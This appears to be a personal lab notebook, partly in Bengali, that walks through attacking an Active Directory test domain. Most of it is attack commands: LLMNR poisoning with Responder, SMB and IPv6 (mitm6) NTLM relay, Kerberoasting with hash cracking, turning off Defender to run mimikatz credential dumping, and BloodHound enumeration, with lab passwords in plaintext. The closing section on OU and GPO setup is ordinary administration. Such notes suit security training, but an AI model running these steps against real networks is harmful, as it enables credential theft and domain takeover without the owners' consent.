
## **Deploying domain,creating user&group,join vm** ##

Set ip

Host only

Off firewall

Join domain


## **LLMNRpoisoning** ##

sudo apt update

# **kali**

sudo apt install responder hashcat -y


# open terminal in kali

responder -I eth0 -dwv


##in win 10

win+R

\\network\file

-##**Kali**

mkdir lopa

cd lopa

nano hash.txt

nano password.txt

hashcat -m 5600 hash.txt password.txt






























## **SMB** ##



---**Kali Linux **

--Bash

echo "192.168.10.2" > target.txt

cat target.txt

sudo nano /etc/responder/Responder.conf


SMB = Off HTTP = Off HTTPS = Off



--Bash

sudo impacket-ntlmrelayx -tf target.txt -smb2support -i

--Bash

sudo responder -I eth0 -dw

##**server **

\\network\file

##**Kali**

nc 127.0.0.1 11000

---Plaintext

help

shares

---**if problem nc **

##**win10**

netsh advfirewall set allprofiles state off

net start lanmanserver

##kaLI

nmap -p 445 192.168.10.2







## **MITM6** ##


Sudo apt update


sudo apt install mitm6 -y


##**kali**


sudo mitm6 -i eth0 -d lopa.com



##**new terminal**

sudo impacket-ntlmrelayx -t ldap://192.168.10.1 -wh lopa.com --no-acl --no-da -l /home/kali/Desktop/loot




sudo impacket-ntlmrelayx -t ldap://192.168.10.1 -wh lopa.com --no-acl -l loot


##**client10**

#cmd

ipconfig /renew6


##**Windows 10-e Microsoft Edge**



http://server1.lopa.com


#check

cd ~/Desktop/loot 


ls -la


firefox domain_users.html domain_groups.html &


##**loot folder**

domain_users.html


##**kali Terminal 2-te --no-da diye command-ta chalan:**


sudo impacket-ntlmrelayx -t ldap://192.168.10.1 -wh lopa.com --no-acl --no-da -l /home/kali/Desktop/loot


#Plaintext

http://portal.lopa.com



## **Kerberoasting Attack** ##


##PowerShell

New-ADUser -Name "SQL Service Acc" -SamAccountName "sqlservice" -UserPrincipalName 


setspn -a MSSQLSvc/sql.lopa.com:1433 sqlservice


##Kali

#date time fixed


sudo timedatectl set-ntp false

sudo date -s "2026-12-11 20:41:00"


cd /home/kali/Desktop

impacket-GetUserSPNs lopa.com/Administrator:'poi*8' -dc-ip 192.168.10.1 -request -outputfile kerberoast-hashes.txt

cat kerberoast-hashes.txt


nano password.txt


pass

Password123!

poi*8

xyz123



john --format=krb5tgs --wordlist=password.txt kerberoast-hashes.txt

john --show kerberoast-hashes.txt





## **credential dumping** ##

##Kali Terminal

sudo su
responder -I eth0 -dwv

##  **Windows 10-e **

Win + R

\\fakefolder\share

## **Kali new tab**

sudo su
evil-winrm -i 192.168.10.1 -u Administrator -p 'poi*8'

• Windows 10-er Start menu search Windows Defender

•  Virus & threat protection -> Virus & threat protection settings-er Manage settings- click 

toggle OFF:

•	Real-time protection -> Off

•	Cloud-delivered protection -> Off

•	Tamper Protection -> Off

## **Kali Terminal-e giye**

sudo su

mkdir -p /home/kali/Desktop/mimi
cp /usr/share/windows-resources/mimikatz/x64/mimikatz.exe /home/kali/Desktop/mimi/
cd /home/kali/Desktop/mimi
python3 -m http.server 8000

## **Win browser**

http://192.168.10.3:8000

•	click mimikatz.exe

•	Windows 10- --Downloads folder----mimikatz.exe- ----right-click---Run as administrator.

privilege::debug

sekurlsa::logonpasswords

https://github.com/ParrotSec/mimikatz

\
## ** BloodHound  ** ##

##**server powershell full command  **

1.Lab Network back to (NAT and change ip automatic):


New-Item -ItemType Directory -Path "C:\Tools" -Force; [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; Invoke-WebRequest -Uri "https://github.com/davidprowe/BadBlood/archive/refs/heads/master.zip" -OutFile "C:\Tools\BadBlood.zip"; Expand-Archive -Path "C:\Tools\BadBlood.zip" -DestinationPath "C:\Tools" -Force; Rename-Item -Path "C:\Tools\BadBlood-master" -NewName "BadBlood" -Force; Get-ChildItem C:\Tools\BadBlood


1.Lab Network back to (Host-Only check ip):

2. VM Snapshot
   
# Disclaimer Screen Bypass:
Set-ExecutionPolicy Bypass -Scope Process -Force; cd C:\Tools\BadBlood; .\Invoke-BadBlood.ps1

•	PowerShell windows –bethore click- keyboard-e Enter
 Screen-e confirmation prompt -badblood


 
##  ** Kali Linux ** ##

Kali VMware top menu VM -> Settings -> Network Adapter- NAT select

## Kali terminal 

sudo apt update

sudo apt install -y docker.io docker-compose-plugin

sudo systemctl enable --now docker

# # ** IF error then run ** ##

sudo apt update

sudo apt install -y docker.io docker-compose

sudo systemctl enable --now docker


## ** then **

select -No if a dashboard 

## ** Docker Service Start & BloodHound CE Download **

sudo systemctl enable --now docker && sudo mkdir -p /bloodhound && cd /bloodhound && sudo curl -L https://ghst.ly/getbhce -o docker-compose.yml && sudo docker-compose up -d


#Verify: sudo docker compose ps - Enter—6/6 containers Up / healthy

##if afterr verify file not configuted then

mkdir -p /bloodhound && cd /bloodhound && curl -L https://ghst.ly/getbhce -o docker-compose.yml && docker compose up -d

## ** Initial Admin Password **

sudo docker-compose logs bloodhound | grep -i "Initial Password Set To:"


##  Kali Browser (Firefox):

http://localhost:8080/ui/login


##if it not open

cd /bloodhound && sudo docker compose up -d

then Username: admin and Password: oporer copy kora Initial Password

Login credentials dao:

•	Username: admin

•	Password: ri3Zywdn0vgMNgKumxB7IcDgf8ePlRZz(found from initial admin password )

•	First login if ask for new password—set a new password and submit .

•	1Download and Extract SharpHound:.

•	Browser- download a collector link-e click -> go SharpHound section-latest ZIP file- download and extract koro (

VM -> Settings -> Network Adapter- Kali VM-- Host-Only


Sudo su

sudo mkdir -p /var/www/html/drop && sudo find ~/Downloads -name "SharpHound.exe" -exec cp {} /var/www/html/drop/ \; && sudo systemctl start apache2

##  ** if error then use **

cd /home/kali/Downloads

unzip -o *SharpHound*.zip

sudo find /home/kali/Downloads -name "SharpHound.exe" -exec cp {} /var/www/html/drop/ \;

sudo systemctl start apache2

ls -l /var/www/html/drop/


#  ** Windows 10 browser **

http://192.168.10.3/drop/

•	SharpHound.exe-t click kore download


##  ** Kali  **  ##

## ** new terminal cd download  **

bloodhound-python -u Administrator -p 'poi*8' -d lopa.com -ns 192.168.10.1 -c All --zip

##Note: Jodi bloodhound-python: command not found dekhay, tahole samoyik bhabe Kali-te NAT adapter diye sudo apt update && sudo apt install -y bloodhound.py kore abar Host-Only lab network-e firie ene oporer command-ta chalabe).


## 1. BloodHound CE UI-te ZIP File-ta Upload Koro

## copy the zip in Desktop 

cp ~/bh_data/20261212024012_bloodhound.zip /home/kali/Desktop/ && chmod 644 /home/kali/Desktop/20261212024012_bloodhound.zip

•	Kali-r Firefox browser-e http://localhost:8080 -Upload Data 

•	Verify: Top-right ba Administration -> File Ingest tab-e upload status Complete 


EXPLORE-CYPHER

MATCH p=shortestPath((u:User)-[*1..]->(g:Group {name:"DOMAIN ADMINS@LOPA.COM"})) RETURN p






## Organizational Unit (OU), User and Group Active Directory Users 

Windows Server -Server Manager -> Tools -> Active Directory Users and Computers-click

o	lopa.com expand

o	lopa.com-right click- New -> Organizational Unit select
name IT_Department and OK 

2.	OU- User
3.	
o	IT_Department OU-right click New -> User select

o	First name: Lab | Last name: User1 | User logon name: labuser1 (labuser1@lopa.com) -Next 

o	Password: set -----User must change password at next logon uncheck Password never expires --select-> Next -> Finish 


5.	Security Group
6.	
o	IT_Department OU-right click New -> Group select


o	Group name: IT_Admins (Group scope: Global, Group type: Security) ---OK 

o	
o	IT_Admins ------double click-----Members -> Add ---click-> labuser1 Check Names -> OK -> Apply -> OK । (

২: Group Policy Object (GPO) 

o	Server Manager -> Tools -> Group Policy Management-click

o	Left side Forest: lopa.com -> Domains -> lopa.com expand and find IT_Department OU-
o	

2.	new GPO create and link OU
3.	
o	IT_Department OU-right click Create a GPO in this domain, and Link it here... select


o	Name: Block_Control_Panel_GPO ---OK


GPO-

o	Block_Control_Panel_GPO-right click and  Edit... select

o	: User Configuration -> Policies -> Administrative Templates -> Control Panel

o	Right side Prohibit access to Control Panel and PC settings-double click

o	Enabled click Apply -> OK ---Group Policy Management Editor off



Windows Server-powershell:

gpupdate /force

verify Computer Policy update has completed successfully andUser Policy update has completed successfully 

৪: Windows 10 

o	Windows 10 ---Sign out ---Other user select

o	Username: LOPA\labuser1 and password ---Lab@1234 login

2.	GPO
3.	
o	Windows 10-এ Win + R click---- control ----Enter

o	
o	This operation has been cancelled due to restrictions in effect on this computer. Please contact your system administrator." 

(Windows 10-এর CMD-    gpresult /r









